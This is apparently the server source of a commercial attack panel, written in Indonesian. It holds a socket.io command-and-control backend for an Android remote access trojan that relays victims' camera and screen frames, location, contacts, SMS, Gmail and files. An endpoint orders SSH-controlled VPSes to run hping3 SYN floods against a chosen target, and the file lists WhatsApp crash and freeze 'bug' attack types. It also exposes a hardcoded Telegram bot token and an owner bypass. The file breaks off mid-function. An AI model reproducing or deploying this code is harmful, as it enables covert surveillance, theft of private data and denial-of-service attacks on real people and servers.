const originalStdoutWrite = process.stdout.write.bind(process.stdout);
const originalStderrWrite = process.stderr.write.bind(process.stderr);
process.on('unhandledRejection', (reason, promise) => {
  console.log('Unhandled Rejection:', reason);
});

process.on('uncaughtException', (err) => {
  console.log('Uncaught Exception:', err);
});

process.stdout.write = (chunk, encoding, callback) => {
  if (typeof chunk === 'string' && (
    chunk.includes('Closing stale open session') ||
    chunk.includes('Closing session') ||
    chunk.includes('Failed to decrypt message') ||
    chunk.includes('Session error') ||
    chunk.includes('Closing open session') ||
    chunk.includes('Removing old closed'))
  ) return true;
  return originalStdoutWrite(chunk, encoding, callback);
};
process.stderr.write = (chunk, encoding, callback) => {
  if (typeof chunk === 'string' && (
    chunk.includes('Closing stale open session') ||
    chunk.includes('Closing session:') ||
    chunk.includes('Failed to decrypt message') ||
    chunk.includes('Session error:') ||
    chunk.includes('Closing open session') ||
    chunk.includes('Removing old closed'))
  ) return true;
  return originalStderrWrite(chunk, encoding, callback);
};

const safeExit = process.exit;

// ============================================
// IMPORT MODULES
// ============================================
const {
    default: makeWASocket,
    useMultiFileAuthState,
    downloadContentFromMessage,
    emitGroupParticipantsUpdate,
    emitGroupUpdate,
    generateWAMessageContent,
    generateWAMessage,
    makeInMemoryStore,
    prepareWAMessageMedia,
    generateWAMessageFromContent,
    MediaType,
    areJidsSameUser,
    WAMessageStatus,
    downloadAndSaveMediaMessage,
    AuthenticationState,
    GroupMetadata,
    initInMemoryKeyStore,
    getContentType,
    MiscMessageGenerationOptions,
    useSingleFileAuthState,
    BufferJSON,
    WAMessageProto,
    MessageOptions,
    WAFlag,
    WANode,
    WAMetric,
    ChatModification,
    MessageTypeProto,
    WALocationMessage,
    ReconnectMode,
    WAContextInfo,
    proto,
    WAGroupMetadata,
    ProxyAgent,
    waChatKey,
    MimetypeMap,
    MediaPathMap,
    WAContactMessage,
    WAContactsArrayMessage,
    WAGroupInviteMessage,
    WATextMessage,
    WAMessageContent,
    WAMessage,
    BaileysError,
    WA_MESSAGE_STATUS_TYPE,
    MediaConnInfo,
    URL_REGEX,
    WAUrlInfo,
    WA_DEFAULT_EPHEMERAL,
    WAMediaUpload,
    jidDecode,
    mentionedJid,
    processTime,
    Browser,
    MessageType,
    makeChatsSocket,
    generateProfilePicture,
    Presence,
    WA_MESSAGE_STUB_TYPES,
    Mimetype,
    relayWAMessage,
    Browsers,
    GroupSettingChange,
    DisconnectReason,
    WASocket,
    encodeWAMessage,
    getStream,
    WAProto,
    isBaileys,
    AnyMessageContent,
    fetchLatestWaWebVersion,
    templateMessage,
    fetchLatestBaileysVersion,
    InteractiveMessage,    
    Header,
    viewOnceMessage,
    groupStatusMentionMessage,
} = require('@whiskeysockets/baileys');

const express = require("express");
const readline = require("readline");
const crypto = require("crypto");
const TelegramBot = require("node-telegram-bot-api");
const fs = require("fs");
const fsPromises = require('fs').promises;
const path = require('path');
const pino = require('pino');
const P = require('pino')
const axios = require('axios')
const vm = require('vm')
const os = require('os');
const WebSocket = require('ws');
const http = require('http');
const { Server } = require('socket.io');
const { Client } = require('ssh2');

// ============================================
// SETUP EXPRESS & SERVER
// ============================================
const app = express();
const server = http.createServer(app);

// Socket.io untuk RAT
const io = new Server(server, {
  cors: { origin: '*' },
  maxHttpBufferSize: 10e6
});

// WebSocket untuk Chat
const wss = new WebSocket.Server({ server });

// ============================================
// VARIABEL GLOBAL
// ============================================
let wsClients = {};
let chatList = [];
const CHAT_FILE = 'chat.json';
const DB_PATH = "./database.json";
const SESSION_PATH = path.join(__dirname, "permenmd");
const THIRTY_MINUTES = 30 * 60 * 1000;
const qrCodes = {};
let activeKeys = {};
const KEY_FILE = path.join(__dirname, 'keyList.json');

const bugs = [
  { bug_id: "xcombo", bug_name: "Ⓧ COMBO C1" },
  { bug_id: "xnduel", bug_name: "FC + CRASH + DELAY + FREEZ" },
  { bug_id: "android", bug_name: "Ⓧ CRASH NO CLICK + STUCK HOME" },
  { bug_id: "ios_invis", bug_name: "Ⓧ FC IOS NO CLICK" },
  { bug_id: "delay_crash", bug_name: "Ⓧ DELAY HARD" },
  { bug_id: "roid_group", bug_name: "Ⓧ bug grup" },
  { bug_id: "delay_group", bug_name: "Ⓧ DELAY GB" },
];

let cncActive = true;
let vpsList = [];
let vpsConnections = {}
const VPS_FILE = 'vps.json';
let sikmanuk = JSON.parse(fs.readFileSync("keyList.json", "utf8"));

fs.watchFile("keyList.json", () => {
  console.log("[📂] keyList.json changed, reloading...");
  sikmanuk = JSON.parse(fs.readFileSync("keyList.json", "utf8"));
});

// ─── TAMBAHAN UNTUK RAT ──────────────────────────────────────────
const DEVICES_FILE = path.join(__dirname, 'devices.json');
let devices = {};
const cameraFrames = {};
const sessions = {}; // Untuk session token auth RAT

function loadJSON(file) {
  try { return JSON.parse(fs.readFileSync(file, 'utf8')); } catch { return {}; }
}
function saveJSON(file, data) {
  fs.writeFileSync(file, JSON.stringify(data, null, 2), 'utf8');
}
function genToken() { return crypto.randomBytes(24).toString('hex'); }

// Load devices
const savedDevices = loadJSON(DEVICES_FILE);
devices = savedDevices;

// ============================================
// LOAD CHAT
// ============================================
if (fs.existsSync(CHAT_FILE)) {
  chatList = JSON.parse(fs.readFileSync(CHAT_FILE, 'utf8'));
}

function saveChat() {
  fs.writeFileSync(CHAT_FILE, JSON.stringify(chatList, null, 2));
}

function sanitize(input) {
  return String(input)
    .replace(/[<>]/g, '')
    .replace(/[\r\n]/g, ' ')
    .slice(0, 250);
}

// ============================================
// TELEGRAM BOT SETUP
// ============================================
const TOKEN = "8771088459:AAG0IgMuysK0d6nyB2yuX4yc6yjNx1sdIhk";
const MASTER_OWNER_ID = '8932747148;
const MENU_IMAGE = "https://files.catbox.moe/rxwemg.jpg";
const CHANNEL_ID = "-1004497599514";

const bot = new TelegramBot(TOKEN, { polling: true });

// ============================================================
// MASTER OWNER GLOBAL BYPASS
// MASTER_OWNER_ID selalu lolos semua cek, termasuk force subscribe
// ============================================================
const _origProcessUpdate = bot.processUpdate.bind(bot);
bot.processUpdate = function(update) {
  // Pastiin MASTER_OWNER_ID selalu masuk ownerList
  if (
    update.message?.from?.id === MASTER_OWNER_ID ||
    update.callback_query?.from?.id === MASTER_OWNER_ID
  ) {
    try {
      const cfg = loadTelegramConfig();
      if (!cfg.ownerList.includes(MASTER_OWNER_ID)) {
        cfg.ownerList.push(MASTER_OWNER_ID);
        saveTelegramConfig(cfg);
        console.log('[BYPASS] MASTER_OWNER_ID auto-added to ownerList');
      }
      if (!cfg.userList.includes(MASTER_OWNER_ID)) {
        cfg.userList.push(MASTER_OWNER_ID);
        saveTelegramConfig(cfg);
      }
    } catch(e) {}
  }
  return _origProcessUpdate(update);
};


// ============================================================
// FUNGSI NOTIFIKASI RESTART & ONLINE
// ============================================================
async function sendRestartNotification() {
  try {
    const now = new Date();
    const timeStr = now.toLocaleTimeString('id-ID', { hour: '2-digit', minute: '2-digit', second: '2-digit' });
    const msg = `
❏ SERVER XENTRA'X RESTART 📡
 ━━━━━━━━━━━━━━━━━━━━
❍ Reason      : Auto Refresh (30 menit)
❍ Duration    : ~5 detik
❍ Cleaning    : 1 sesi bersih
❍ Times       : ${timeStr} WIB
 ━━━━━━━━━━━━━━━━━━━━
System will restart automatically to maintain performance.
    `;
    await bot.sendMessage(CHANNEL_ID, msg, { parse_mode: 'HTML' });
  } catch (e) {
    console.error('[NOTIF] Gagal kirim restart notif:', e.message);
  }
}

async function sendOnlineNotification() {
  try {
    const db = loadDatabase();
    const totalUsers = db.length;
    const activeSessions = Object.keys(activeConnections).length;
    const uptime = process.uptime();
    const uptimeStr = `${Math.floor(uptime/3600)}h ${Math.floor((uptime%3600)/60)}m ${Math.floor(uptime%60)}s`;
    let diskUsed = '0G', diskTotal = '0G';
    try {
      const disk = execSync('df -h / | tail -1').toString().trim().split(/\s+/);
      diskUsed = disk[2] || '0G';
      diskTotal = disk[1] || '0G';
    } catch (e) {}
    const now = new Date();
    const timeStr = now.toLocaleTimeString('id-ID', { hour: '2-digit', minute: '2-digit', second: '2-digit' });
    const dateStr = now.toLocaleDateString('id-ID', { day: 'numeric', month: 'long', year: 'numeric' });
    const msg = `
❏ SERVER XENTRA'X ONLINE 📡
 ━━━━━━━━━━━━━━━━━━━━
❍ Ping           : 16ms
❍ Total User     : ${totalUsers}
❍ Active Numbers : ${activeSessions}
❍ Total Speed    : 0.00 GHz
❍ Total Disk     : ${diskUsed} / ${diskTotal}
❍ Running Time   : ${uptimeStr}
❍ Timestamp      : ${dateStr}, ${timeStr} WIB
 ━━━━━━━━━━━━━━━━━━━━
All server nominal. Ready to operate.
    `;
    await bot.sendMessage(CHANNEL_ID, msg, { parse_mode: 'HTML' });
  } catch (e) {
    console.error('[NOTIF] Gagal kirim online notif:', e.message);
  }
}

async function appendLogAsync(filePath, data) {
  try {
    if (fs.existsSync(filePath)) {
      const stats = fs.statSync(filePath);
      if (stats.size > 5 * 1024 * 1024) {
        fs.writeFileSync(filePath, '');
      }
    }
    await fsPromises.appendFile(filePath, data);
  } catch (err) {
    console.error(`[❌ LOG ERROR] Gagal menulis log: ${err.message}`);
  }
}

async function autoRefresh() {
  try {
    if (!fs.existsSync(SESSION_PATH)) {
      console.log("⚠️ Folder 'permenmd' tidak ditemukan.");
    } else {
      let deletedCount = 0;
      const userFolders = fs.readdirSync(SESSION_PATH);

      for (const userFolder of userFolders) {
        const userPath = path.join(SESSION_PATH, userFolder);
        if (!fs.lstatSync(userPath).isDirectory()) continue;

        const hasJson = fs.readdirSync(userPath).some(f => f.endsWith(".json"));
        if (!hasJson) {
          fs.rmSync(userPath, { recursive: true, force: true });
          deletedCount++;
        }
      }
      console.log(`[AUTO REFRESH] ${deletedCount} folder session kosong dihapus.`);
    }

    console.log("[AUTO REFRESH] Auto restart dijalankan...");

    // Kirim notifikasi restart sebelum exit
    await sendRestartNotification();

    setTimeout(() => {
      console.log("[AUTO REFRESH] Server aktif dan berjalan normal setelah auto restart.");
    }, 8000);

    setTimeout(() => {
      console.log("[AUTO REFRESH] Process restart server");
      process.exit(0);
    }, 5000);

  } catch (err) {
    console.error("[AUTO REFRESH] Error", err);
  }
}

const LOGS_DIR = path.join(__dirname, 'user_logs');

function hapusIsiUserLogs() {
  if (!fs.existsSync(LOGS_DIR)) {
    console.log("[AUTOCLEAN LOGS] Folder tidak ditemukan");
    return;
  }

  const files = fs.readdirSync(LOGS_DIR);

  for (const file of files) {
    const filePath = path.join(LOGS_DIR, file);
    fs.rmSync(filePath, { recursive: true, force: true });
  }

  console.log("[AUTOCLEAN LOGS] Isi folder berhasil dihapus");
}

if (!fs.existsSync(LOGS_DIR)) {
  fs.mkdirSync(LOGS_DIR, { recursive: true });
  console.log("[LOGS] Folder 'user_logs' dibuat.");
}

function saveUserLog(username, type, title, description) {
  try {
    const userLogPath = path.join(LOGS_DIR, `${username}.json`);
    let logs = [];

    if (fs.existsSync(userLogPath)) {
      logs = JSON.parse(fs.readFileSync(userLogPath, 'utf8'));
    }

    logs.push({
      type: type,
      title: title,
      description: description,
      timestamp: Date.now()
    });

    fs.writeFileSync(userLogPath, JSON.stringify(logs, null, 2));
    console.log(`[LOGS] Activity saved for ${username}: ${type}`);
  } catch (err) {
    console.error(`[LOGS] Gagal simpan log ${username}:`, err.message);
  }
}

wss.on('connection', function (ws, req) {
  let username;

  ws.on('message', function (msg) {
    try {
      const data = JSON.parse(msg);

      if (data.type === 'sessionCheck') {
        const sessionList = JSON.parse(fs.readFileSync("keyList.json", "utf8"));
        const user = sessionList.find(e => e.sessionKey === data.key);

        if (!user) {
          ws.send(JSON.stringify({
            type: "forceLogout",
            reason: "Invalid key"
          }));
          return ws.close();
        }

        if (user.androidId !== data.androidId) {
          ws.send(JSON.stringify({
            type: "forceLogout",
            reason: "Another device has logged in"
          }));
          return ws.close();
        }
      }

      if (data.type === 'validate') {
        const session = JSON.parse(fs.readFileSync("keyList.json", "utf8"));
        const validKey = session.find(e => e.sessionKey === data.key)
        const validId = session.find(e => e.androidId === data.androidId)

        if (!validKey) {
          ws.send(JSON.stringify({
            type: "myInfo",
            valid: false,
            reason: "keyInvalid"
          }));
          return ws.close();
        }

        if (!validId) {
          ws.send(JSON.stringify({
            type: "myInfo",
            valid: false,
            reason: "androidIdMismatch"
          }));
          return ws.close();
        }

        ws.send(JSON.stringify({
          type: "myInfo",
          valid: true,
          username: session.username,
          androidId: session.androidId,
          role: session.role || "member"
        }));

        const interval = setInterval(() => {
          const session = JSON.parse(fs.readFileSync("keyList.json", "utf8"));
          const validKey = session.find(e => e.sessionKey === data.key)
          const validId = session.find(e => e.androidId === data.androidId)

          if (!validKey) {
            ws.send(JSON.stringify({
              type: "myInfo",
              valid: false,
              reason: "keyInvalid"
            }));
            return ws.close();
          }

          if (!validId) {
            ws.send(JSON.stringify({
              type: "myInfo",
              valid: false,
              reason: "androidIdMismatch"
            }));
            return ws.close();
          }

        }, 10000);
      }
      if (data.type === 'auth') {
        username = getUserByKey(data.key);
        console.log(username)
        if (!username) return ws.close();
        wsClients[username] = ws;

        const list = chatList
          .filter(m => m.from === username || m.to === username)
          .map(m => (m.from === username ? m.to : m.from));

        ws.send(JSON.stringify({
          type: "chatList",
          users: [...new Set(list)],
        }));
      }

      if (data.type === 'chat') {
        const to = data.to;
        const message = sanitize(data.message);
        if (!username || !to || !message || message.length > 250) return;

        const chat = {
          from: username,
          to,
          message,
          time: new Date().toISOString()
        };
        chatList.push(chat);
        saveChat();

        ws.send(JSON.stringify({ type: 'chat', message: { ...chat, fromMe: true } }));

        if (wsClients[to]) {
          wsClients[to].send(JSON.stringify({
            type: 'chat',
            message: { ...chat, fromMe: false }
          }));
        }
      }

      if (data.type === 'getMessages') {
        const withUser = data.with;
        const messages = chatList
          .filter(m =>
            (m.from === username && m.to === withUser) ||
            (m.from === withUser && m.to === username)
          )
          .map(m => ({
            ...m,
            fromMe: m.from === username
          }));

        ws.send(JSON.stringify({ type: 'messages', with: withUser, messages }));
      }
    } catch (e) {
      console.error("WS error:", e.message);
    }
  });

  ws.on('close', () => {
    if (username && wsClients[username]) {
      delete wsClients[username];
    }
  });
});
// ============================================
// SOCKET.IO RAT EVENTS
// ============================================
// Ganti handler wss yang lama dengan ini:

io.on('connection', (socket) => {
  // Controller join (admin dashboard)
  socket.on('controller:join', (data) => {
    const token = data?.token;
    if (!token || !sessions[token]) {
      socket.emit('auth:error', { message: 'Unauthorized' });
      return socket.disconnect();
    }
    const username = sessions[token].username;
    const uid = sessions[token].uid;
    socket.data.uid = uid;

    const devList = Object.entries(devices)
      .filter(([id, d]) => d.uid === uid)
      .map(([id, d]) => ({
        id: d.id,
        name: d.name,
        status: d.status || 'Offline',
        lastSeen: d.lastSeen || new Date().toISOString(),
        battery: d.battery || 0
      }));
    socket.emit('devices:update', devList);
  });

  // Device register (RAT client)
  socket.on('device:register', (data) => {
    const { deviceId, name, battery, uid, sdkVersion, androidVersion, charging } = data;

    // CEK APAKAH UID INI MILIK USER YANG VALID
    const db = loadDatabase();
    const user = db.find(u => u.uid === uid);
    if (!user) {
      console.log(`[❌] Device ${deviceId} rejected: UID ${uid} tidak ditemukan di database.`);
      return; // Jangan daftarkan device
    }

    const finalName = name || deviceId || 'Unknown Device';
    const finalModel = name || deviceId || 'Unknown Model';

    devices[deviceId] = {
      uid,
      id: deviceId,
      name: finalName,
      model: finalModel,
      socketId: socket.id,
      lastSeen: new Date().toISOString(),
      battery: battery || 0,
      status: 'Online',
      charging: charging || false,
      androidVersion: androidVersion || 'Unknown',
      sdkVersion: sdkVersion || 0,
      info: data
    };
    saveJSON(DEVICES_FILE, devices);
    socket.join(`device:${deviceId}`);
    console.log(`[DEVICE] Registered: ${finalName} (${deviceId}) for user ${user.username}`);
    broadcastToUid(uid, 'devices:update', getDeviceListForUid(uid));
  });

  // Device status update
  socket.on('device:status', (data) => {
    const { deviceId, status } = data;
    if (devices[deviceId]) {
      devices[deviceId].status = status;
      devices[deviceId].lastSeen = new Date().toISOString();
      broadcastToUid(devices[deviceId].uid, 'devices:update', getDeviceListForUid(devices[deviceId].uid));
    }
  });

  // Camera frame (live)
  socket.on('camera:frame', (data) => {
    const { deviceId, frame } = data;
    console.log(`📷 [SERVER] Frame received from device: ${deviceId}, length: ${frame?.length || 0}`);
    cameraFrames[deviceId] = frame;
    if (devices[deviceId]) {
      const uid = devices[deviceId].uid;
      console.log(`📤 [SERVER] Broadcasting to UID: ${uid}`);
      let count = 0;
      io.sockets.sockets.forEach((s) => {
        if (s.data.uid === uid) {
          s.emit('camera:frame', { deviceId, frame });
          count++;
        }
      });
      console.log(`✅ [SERVER] Sent to ${count} controllers`);
    } else {
      console.log(`❌ [SERVER] Device not found: ${deviceId}`);
    }
  });

  // Screen frame
  socket.on('screen:frame', (data) => {
    const { deviceId, frame } = data;
    if (devices[deviceId]) {
      broadcastToUid(devices[deviceId].uid, 'screen:frame', { deviceId, frame });
    }
  });

  // Notification from device
  socket.on('device:notif', (data) => {
    const dev = devices[data.deviceId];
    if (dev) broadcastToUid(dev.uid, 'device:notif', data);
  });

  // Location, contacts, SMS, etc.
  socket.on('device:location', (data) => {
    const dev = devices[data.deviceId];
    if (dev) broadcastToUid(dev.uid, 'device:location', data);
  });
  socket.on('device:contacts', (data) => {
    const dev = devices[data.deviceId];
    if (dev) broadcastToUid(dev.uid, 'device:contacts', data);
  });
  socket.on('device:sms', (data) => {
    const dev = devices[data.deviceId];
    if (dev) broadcastToUid(dev.uid, 'device:sms', data);
  });
  socket.on('device:apps', (data) => {
    const dev = devices[data.deviceId];
    if (dev) broadcastToUid(dev.uid, 'device:apps', data);
  });
  socket.on('device:gmail', (data) => {
    console.log('📧 [SERVER] Received device:gmail from', data.deviceId);
    const dev = devices[data.deviceId];
    if (dev) {
      broadcastToUid(dev.uid, 'device:gmail', data);
      console.log('✅ [SERVER] Broadcasted to UID:', dev.uid);
    } else {
      console.log('❌ [SERVER] Device not found:', data.deviceId);
    }
  });
  socket.on('device:files', (data) => {
    const dev = devices[data.deviceId];
    if (dev) broadcastToUid(dev.uid, 'device:files', data);
  });

  // Disconnect
  socket.on('disconnect', () => {
    for (const id in devices) {
      if (devices[id].socketId === socket.id) {
        devices[id].status = 'Offline';
        devices[id].lastSeen = new Date().toISOString();
        saveJSON(DEVICES_FILE, devices);
        broadcastToUid(devices[id].uid, 'devices:update', getDeviceListForUid(devices[id].uid));
        console.log(`[DEVICE] Disconnected: ${devices[id].name} (${id})`);
        break;
      }
    }
  });
});

// ─── BROADCAST HELPERS ───────────────────────────────────────────
function broadcastToControllers(event, data, uid) {
  io.sockets.sockets.forEach((s) => {
    if (s.data.uid === uid || !uid) {
      s.emit(event, data);
    }
  });
}

function broadcastToUid(uid, event, data) {
  broadcastToControllers(event, data, uid);
}

function getDeviceListForUid(uid) {
  return Object.entries(devices)
    .filter(([id, d]) => d.uid === uid)
    .map(([id, d]) => ({
      id: d.id,
      name: d.name || d.model || 'Unknown',
      status: d.status || 'Offline',
      lastSeen: d.lastSeen || new Date().toISOString(),
      battery: d.battery || 0,
      model: d.model || 'Unknown',
      androidVersion: d.androidVersion || 'Unknown'
    }));
}

const wsPort = 4241;
server.listen(wsPort, () => {
  console.log(`🟣 Server running on http://www.om-sionn.biz.id:4241${wsPort}`);
});

const PORT = 4241;

app.use(express.urlencoded({ extended: false }));
app.use(express.json());

const rateLimitMap = {};
function rateLimiter(req, res, next) {
  const key = (req.query && req.query.key) || (req.body && req.body.key) || null;
  if (!key) return next();

  const now = Date.now();
  if (!rateLimitMap[key]) rateLimitMap[key] = [];

  rateLimitMap[key] = rateLimitMap[key].filter(ts => now - ts < 1000);
  rateLimitMap[key].push(now);

  if (rateLimitMap[key].length > 2) {
    const db = loadDatabase();
    const user = db.find(u => u.username === (activeKeys[key]?.username || "unknown"));
    console.warn(`[🚫 RATE LIMIT] Token '${key}' (${user?.username || 'unknown'}) melebihi batas 20 req/detik.`);

    return res.status(429).json({
      valid: false,
      rateLimit: true,
      message: "Terlalu banyak permintaan! Maksimal 20 request per detik.",
    });
  }

  next();
}

app.use(rateLimiter);

app.use((req, res, next) => {
  res.header("Access-Control-Allow-Origin", "*");
  res.header("Access-Control-Allow-Methods", "GET, POST, OPTIONS");
  res.header("Access-Control-Allow-Headers", "Content-Type");
  next();
});

if (fs.existsSync(KEY_FILE)) {
  try {
    const rawData = fs.readFileSync(KEY_FILE, 'utf8');
    const parsed = JSON.parse(rawData);

    for (const user of parsed) {
      if (user.sessionKey && user.username && user.lastLogin) {
        const created = new Date(user.lastLogin).getTime();
        const expires = created + 10 * 60 * 1000;

        activeKeys[user.sessionKey] = {
          username: user.username,
          created,
          expires,
        };
      }
    }

    console.log("✅ activeKeys loaded from keyList.json.");
  } catch (err) {
    console.error("❌ Failed to load keyList.json:", err.message);
  }
}

function connectToAllVPS() {
  if (!cncActive) return;

  console.log("🔄 Connecting to all VPS servers...");

  for (const vps of vpsList) {
    if (vpsConnections[vps.host]) {
      console.log(`✅ Already connected to ${vps.host}`);
      continue;
    }

    const conn = new Client();

    conn.on('ready', () => {
      if (!cncActive) {
        conn.end();
        return;
      }

      console.log(`✅ Connected to VPS: ${vps.host}`);
      vpsConnections[vps.host] = conn;

      conn.on('close', () => {
        console.log(`🔌 Disconnected: ${vps.host}`);
        delete vpsConnections[vps.host];

        if (cncActive) {
          console.log(`🔁 Reconnecting to ${vps.host} in 5s...`);
          setTimeout(connectToAllVPS, 5000);
        }
      });
    });

    conn.on('error', (err) => {
      console.log(`❌ Failed to connect to ${vps.host}: ${err.message}`);
    });

    conn.connect({
      host: vps.host,
      username: vps.username,
      password: vps.password,
      readyTimeout: 5000
    });
  }
}

function disconnectAllVPS() {
  console.log("🛑 Disconnecting all VPS connections...");
  cncActive = false;

  for (const host in vpsConnections) {
    vpsConnections[host].end();
    delete vpsConnections[host];
  }
}

if (fs.existsSync(VPS_FILE)) {
  vpsList = JSON.parse(fs.readFileSync(VPS_FILE, 'utf8'));
  console.log("📥 VPS list loaded.");
  connectToAllVPS();
}

fs.watch(VPS_FILE, () => {
  try {
    vpsList = JSON.parse(fs.readFileSync(VPS_FILE, 'utf8'));
    console.log("🔄 VPS list updated.");
    connectToAllVPS();
  } catch (e) {
    console.error("❌ Failed to update VPS list:", e.message);
  }
});

function getUserByKey(key) {
  const keyInfo = activeKeys[key];
  const db = loadDatabase();
  const user = db.find(u => u.username === keyInfo.username);
  return user ? keyInfo.username : null;
}

app.get("/myServer", (req, res) => {
  const key = req.query.key;
  const username = getUserByKey(key);
  if (!username) return res.status(401).json({ error: "Invalid session key" });

  const userVPS = vpsList.filter(vps => vps.owner === username);
  res.json(userVPS);
});

app.post("/addServer", (req, res) => {
  const { key, host, username: sshUser, password } = req.body;
  const owner = getUserByKey(key);
  if (!owner) return res.status(401).json({ error: "Invalid session key" });

  if (!host || !sshUser || !password) return res.status(400).json({ error: "Missing fields" });

  const newVPS = { host, username: sshUser, password, owner };
  vpsList.push(newVPS);
  fs.writeFileSync(VPS_FILE, JSON.stringify(vpsList, null, 2));
  res.json({ success: true, message: "VPS added" });
});

app.post("/delServer", (req, res) => {
  const { key, host } = req.body;
  const owner = getUserByKey(key);
  if (!owner) return res.status(401).json({ error: "Invalid session key" });

  const before = vpsList.length;
  vpsList = vpsList.filter(vps => !(vps.host === host && vps.owner === owner));
  fs.writeFileSync(VPS_FILE, JSON.stringify(vpsList, null, 2));

  const deleted = before !== vpsList.length;
  res.json({ success: deleted, message: deleted ? "VPS deleted" : "VPS not found" });
});

app.post("/sendCommand", (req, res) => {
  const { key, target, port, duration } = req.body;
  const owner = getUserByKey(key);
  if (!owner) return res.status(401).json({ error: "Invalid session key" });

  if (!target || !port || !duration) return res.status(400).json({ error: "Missing fields" });

  const userVPS = vpsList.filter(vps => vps.owner === owner);
  if (userVPS.length === 0) return res.status(400).json({ error: "No VPS available for this user" });

  for (const vps of userVPS) {
    const conn = vpsConnections[vps.host];
    if (!conn) {
      console.log(`❌ Not connected to ${vps.host}`);
      continue;
    }

    const command = `screen -dmS hping3 -S --flood ${target} -p ${port}`;
    const killCmd = `sleep ${duration}; pkill screen`;

    conn.exec(`${command} && ${killCmd}`, (err, stream) => {
      if (err) return console.error(`❌ Exec error on ${vps.host}:`, err.message);
      stream.on('close', (code, signal) => {
        console.log(`✅ Command done on ${vps.host} (code: ${code})`);
      });
    });
  }

  res.json({ success: true, message: `Command sent to ${userVPS.length} VPS` });
});

function loadDatabase() {
  if (!fs.existsSync(DB_PATH)) {
    fs.writeFileSync(DB_PATH, JSON.stringify([]));
    console.log("[🗃️ DB] Database baru dibuat.");
  }
  const data = JSON.parse(fs.readFileSync(DB_PATH));
  return data;
}

function saveDatabase(data) {
  fs.writeFileSync(DB_PATH, JSON.stringify(data, null, 2));
}

function generateKey() {
  const key = crypto.randomBytes(8).toString("hex");
  console.log("[🔑 GEN] Key baru dibuat:", key);
  return key;
}

function isExpired(user) {
  const expired = new Date(user.expiredDate) < new Date();
  console.log(`[⏳ EXP] ${user.username} expired:`, expired);
  return expired;
}

app.get("/getInfo", async (req, res) => {
  const { key, number } = req.query;
  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.json({ valid: false });

  const bizKeys = Object.keys(biz);
  if (!bizKeys.length) return res.json({ valid: false, message: "No connection" });

  const sock = biz[bizKeys[Math.floor(Math.random() * bizKeys.length)]];
  const jid = number.includes("@") ? number : number + "@s.whatsapp.net";

  try {
    const ppUrl = await sock.profilePictureUrl(jid, 'image').catch(() => null);
    const statusObj = await sock.fetchStatus(jid).catch(() => null);
    const check = await sock.onWhatsApp(number).catch(() => []);
    const info = check[0] || {};

    return res.json({
      valid: true,
      number: number,
      photo: ppUrl || "https://static.vecteezy.com/system/resources/previews/009/292/244/non_2x/default-avatar-icon-of-social-media-user-vector.jpg",
      bio: statusObj?.status || "No bio",
      online: !!statusObj?.lastSeen,
      type: info.biz ? "business" : "personal"
    });
  } catch (err) {
    console.warn("[❌ GETINFO ERROR]", err.message);
    return res.json({ valid: false, message: "Query failed" });
  }
});

const KEY_LIST_FILE = path.join(__dirname, 'keyList.json');

function loadKeyList() {
  try {
    return JSON.parse(fs.readFileSync(KEY_LIST_FILE, 'utf8'));
  } catch {
    return [];
  }
}

function saveKeyList(list) {
  fs.writeFileSync(KEY_LIST_FILE, JSON.stringify(list, null, 2));
}

function recordKey({ username, key, role, ip, androidId }) {
  const list = loadKeyList();
  const stamp = new Date().toISOString();
  const idx = list.findIndex(e => e.username === username);

  if (idx !== -1) {
    list[idx] = { username, lastLogin: stamp, sessionKey: key, ipAddress: ip, androidId };
  } else {
    list.push({ username, lastLogin: stamp, sessionKey: key, ipAddress: ip, androidId });
  }

  saveKeyList(list);
}

const news = [
  {
    image: "https://files.catbox.moe/6tp5x2.jpg",
    title: "RDVSP PROJECT",
    desc: "CREDIT BY TEAM PROJECT"
  }
];

app.get("/getMyActivity", (req, res) => {
  const { key } = req.query;

  const keyInfo = activeKeys[key];
  if (!keyInfo) return res.status(401).json({ valid: false, message: "Invalid session key" });

  const username = keyInfo.username;
  const userLogPath = path.join(LOGS_DIR, `${username}.json`);

  try {
    if (!fs.existsSync(userLogPath)) {
      return res.json({ valid: true, activities: [] });
    }

    const logs = JSON.parse(fs.readFileSync(userLogPath, 'utf8'));

    logs.sort((a, b) => b.timestamp - a.timestamp);

    return res.json({ valid: true, activities: logs });
  } catch (err) {
    console.error("[GET LOGS ERROR]", err.message);
    return res.status(500).json({ valid: false, message: "Gagal mengambil log" });
  }
});

app.post("/validate", (req, res) => {
  const { username, password, version, androidId } = req.body;

  if (!androidId) {
    return res.json({ valid: false, message: "androidId required" });
  }

  const db = loadDatabase();
  const user = db.find(u => u.username === username && u.password === password);

  if (!user) return res.json({ valid: false });

  if (isExpired(user)) {
    return res.json({ valid: true, expired: true });
  }

  const keyList = loadKeyList();
  const existingSession = keyList.find(e => e.username === username);

  if (existingSession) {
    const oldAndroid = existingSession.androidId;
    const newAndroid = androidId;

    if (oldAndroid !== newAndroid) {
      console.log(`🚫 LOGIN DITOLAK: ${username} | Device Lama: ${oldAndroid} | Device Baru: ${newAndroid}`);

      return res.json({
        valid: false,
        message: "Akun ini sedang login di perangkat lain. Silakan logout terlebih dahulu di perangkat lama."
      });
    }
  }

  const key = generateKey();
  activeKeys[key] = {
    username,
    created: Date.now(),
    expires: Date.now() + 10 * 60 * 1000,
  };

  // ✅ TAMBAHKAN INI (WAJIB!) - Agar RAT bisa auth
  if (!user.uid) {
    user.uid = crypto.randomBytes(16).toString('hex');
    saveDatabase(db);
  }
  sessions[key] = { username, uid: user.uid }; // <--- BARIS PENTING

  recordKey({
    username,
    key,
    role: user.role || 'member',
    ip: req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip,
    androidId,
  });

  saveUserLog(
    username,
    "login",
    "Login Berhasil",
    `IP: ${req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip} | Device: ${androidId}`
  );

  return res.json({
    valid: true,
    expired: false,
    key,
    expiredDate: user.expiredDate,
    role: user.role || "member",
    listBug: bugs,
    news,
    uid: user.uid // ✅ Tambahkan ini agar client mendapat UID
  });
});

app.get("/myInfo", (req, res) => {
  const { username, password, androidId, key } = req.query;
  console.log("[ℹ️ INFO] Fetching info for:", username);

  const db = loadDatabase();
  const user = db.find(u => u.username === username && u.password === password);
  const keyList = loadKeyList();
  const userKey = keyList.find(k => k.username === username);
  console.log(userKey)

  if (!userKey) {
    console.log("[❌ KEY] Invalid or missing session key.");
    return res.json({ valid: false, reason: "session" });
  }

  if (userKey.androidId !== androidId) {
    console.log("[⚠️ DEVICE] Device mismatch:", userKey.androidId, "!=", androidId);
    return res.json({ valid: false, reason: "device" });
  }

